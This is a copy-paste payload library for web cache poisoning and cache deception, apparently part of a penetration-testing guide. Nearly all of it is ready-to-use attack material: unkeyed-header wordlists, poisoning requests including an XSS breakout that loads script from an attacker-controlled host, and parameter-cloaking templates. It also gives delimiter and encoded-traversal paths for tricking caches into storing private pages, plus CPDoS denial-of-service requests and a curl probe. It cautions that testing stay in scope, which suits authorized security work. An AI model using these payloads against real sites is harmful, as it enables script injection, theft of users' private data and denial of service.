# Payloads & Tooling (Copy-Paste Library)

Copy-paste material: unkeyed-header list, deception path/delimiter/directory lists, CDN
cache-status headers, and tool config. Replace `‹…›` placeholders; keep a cache-buster on
every request and test your own key (`01` §6). Swap `alert(1)`/beacons for a scoped PoC in
client work.

---

## 1. Unkeyed-header wordlist (poisoning)

```
X-Forwarded-Host
X-Forwarded-Scheme
X-Forwarded-Proto
X-Forwarded-Port
X-Forwarded-For
X-Forwarded-Server
X-Forwarded-SSL
X-Forwarded-Protocol
X-Forwarded-Path
Forwarded                     # RFC 7239: host=…;proto=…
X-Host
X-Original-URL                # path override (Symfony/Zend/Drupal)
X-Rewrite-URL
X-Original-Host
X-HTTP-Method-Override        # fat-GET helper + CPDoS HMO
X-Method-Override
X-HTTP-Method
Front-End-Https
X-ProxyUser-Ip
X-Real-IP
True-Client-IP
CF-Connecting-IP
Fastly-Client-IP
X-Azure-Ref
X-Amz-Cf-Id
# app-specific (found by Param Miner): translate, bucket, path_info, debug, origin
```

## 2. CDN / cache cache-status headers (hit oracles)

```
X-Cache: hit | miss | dynamic | refresh          # generic / Akamai
CF-Cache-Status: HIT|MISS|DYNAMIC|EXPIRED|BYPASS  # Cloudflare
X-Cache + X-Served-By + X-Cache-Hits              # Fastly
X-Cache: Hit from cloudfront + X-Amz-Cf-Pop/-Id   # CloudFront
Age: N                                            # seconds in a shared cache
X-Varnish / Via                                   # Varnish
X-Proxy-Cache / X-Cache-Status                    # Nginx proxy_cache
Cache-Control / Expires / Vary                    # cacheability inputs
Pragma: akamai-x-get-cache-key  → X-Cache-Key     # Akamai: dump the key
```

## 3. Poisoning payload snippets

**Resource-import / XSS via X-Forwarded-Host:**
```
GET /?cb=‹rand› HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
# XSS variant (attribute/meta breakout):
X-Forwarded-Host: ‹YOUR-HOST›"></meta><script src=//‹YOUR-HOST›/x.js></script>
```

**Open redirect (host + scheme):**
```
GET /?cb=‹rand› HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
X-Forwarded-Scheme: nothttps
```

**Unkeyed query / param:**
```
GET /?evil=‹payload›&cb=‹rand› HTTP/1.1
Cookie: cb=‹rand›                 # keyed buster when the query is unkeyed
GET /?utm_content=‹payload› HTTP/1.1
```

**Fat GET (+ method override):**
```
GET /?param=innocent&cb=‹rand› HTTP/1.1
X-HTTP-Method-Override: POST
Content-Type: application/x-www-form-urlencoded
Content-Length: 19

param=‹payload›
```

**Parameter cloaking / pollution:**
```
GET /?example=123?excluded_param=‹payload›&cb=‹rand› HTTP/1.1        # ? cloaking
GET /?keyed=abc&excluded=123;keyed=‹payload›&cb=‹rand› HTTP/1.1      # ; cloaking (Rails)
GET /jsonp?callback=innocentFn&callback=‹payload›&cb=‹rand› HTTP/1.1 # pollution
```

**Unkeyed port:**
```
GET /?cb=‹rand› HTTP/1.1
Host: ‹TARGET›:1337
```

## 4. Deception path lists

**Static extensions (append to a dynamic path):**
```
.css .js .ico .png .gif .jpg .jpeg .svg .webp .woff .woff2 .ttf .eot
.txt .pdf .json .xml .map .exe .zip .html
```

**Delimiters (origin truncates; cache keeps) — sweep with these:**
```
;        → /account;wcd.css          (Spring matrix var)
.        → /account.css              (Rails format)
%00      → /account%00wcd.js         (OpenLiteSpeed)
%0a %0d  → /users/account%0awcd.css  (Nginx prefix rewrite)
%09 %0c  → tab / form-feed
%23      → /account%23wcd.css        (# decode discrepancy)
%3f      → /myaccount%3fwcd.css      (? decode/rule-order)
%5c      → /account%5cwcd.css        (backslash → / on IIS)
,  & = $ → misc framework delimiters
```

**Static directory prefixes (cache-always-static):**
```
/static /assets /wp-content /media /templates /public /shared /resources
/cdn-cgi /images /img /css /js /fonts /dist /build /_next /node_modules
```

**Static file names (exact-name cache rules):**
```
robots.txt  favicon.ico  index.html  sitemap.xml  crossdomain.xml  humans.txt
```

**Encoded dot-segments (traversal; encode per direction):**
```
..%2f           %2e%2e%2f          %2e%2e/            # cache-normalizes case: encode all
/foo/..%2fbar                                          # origin-normalizes case: encode 2nd slash
%252e%252e%252f                                        # double-encode for a double-decoding hop
```

**Deception request templates:**
```
GET /user/123/profile/wcd.css?cb=‹rand› HTTP/1.1        # path-mapping static ext
GET /account;wcd.css?cb=‹rand› HTTP/1.1                 # delimiter
GET /assets/..%2faccount?cb=‹rand› HTTP/1.1             # dir rule, origin normalizes
GET /account;%2f%2e%2e%2fstatic?cb=‹rand› HTTP/1.1      # dir rule, cache normalizes
GET /account%2f%2e%2e%2findex.html?cb=‹rand› HTTP/1.1   # filename rule via traversal
```

## 5. CPDoS snippets (lab / self-keyed only)

```
# HHO
GET /?cb=‹rand› HTTP/1.1
X-Oversize-Header: ‹~20KB of A›
# HMC
GET /?cb=‹rand› HTTP/1.1
X-Meta-Char: ‹\n or \r or \a›
# HMO
GET /?cb=‹rand› HTTP/1.1
X-HTTP-Method-Override: DELETE
```

## 6. Tooling

### Param Miner (Burp extension — the primary tool)
- Install from the BApp Store. Right-click a request → **Guess headers / Guess cookies /
  Guess GET parameters** to find **unkeyed inputs**.
- **Settings to enable:** *Add dynamic cachebuster* (unique per request — safe live
  testing), *Add static/fat cachebuster*, *Guess params* for unkeyed-query detection, and
  the cache-poisoning-specific checks. Expand the wordlist (it was seeded by scanning PHP
  projects for header names).
- ⚑ If a poison reproduces in Burp but not a browser, a leftover Param Miner cache-buster
  param or a keyed `Accept-Encoding`/`Vary` is scoping the key.

### Burp Suite
- **Repeater** — manual header/param probing; watch cache-status headers; resend to prove
  miss→hit.
- **Intruder** — delimiter/extension/directory sweeps for deception; **turn OFF payload
  URL-encoding** so `%2f`/`%23` reach the wire intact.
- **Comparer / logger** — diff poisoned vs clean responses; spot internal-cache fragment
  bleed (input on pages it was never sent to).

### Other
- **`gotta-cache-em-all`-style sweeps** — Doyhenard's research + PortSwigger labs for the
  parser-discrepancy matrix.
- **Web-Cache-Vulnerability-Scanner (Hackmanit, `wcvs`)** — CLI scanner for poisoning +
  CPDoS across header/param lists.
- **`nuclei`** — templated checks for known X-Forwarded-Host poisoning and WCD patterns.
- **`curl`** — quick manual probe:
  `curl -s -D- 'https://‹TARGET›/?cb=‹rand›' -H 'X-Forwarded-Host: ‹YOUR-HOST›' | less`
  then resend the clean URL and grep the body + `X-Cache`.
- **Collaborator / interactsh** — confirm an import/redirect reaches your host (and a DNS
  hit for blind cases).

---

## Sources

- [Param Miner (GitHub)](https://github.com/PortSwigger/param-miner)
- [Hackmanit — Web Cache Vulnerability Scanner (wcvs)](https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner)
- [PayloadsAllTheThings — Web Cache Deception](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Cache%20Deception)
- [HackTricks — Cache Poisoning / Deception](https://book.hacktricks.xyz/pentesting-web/cache-deception)
- [PortSwigger — Gotta cache 'em all (Doyhenard, 2024)](https://portswigger.net/research/gotta-cache-em-all)
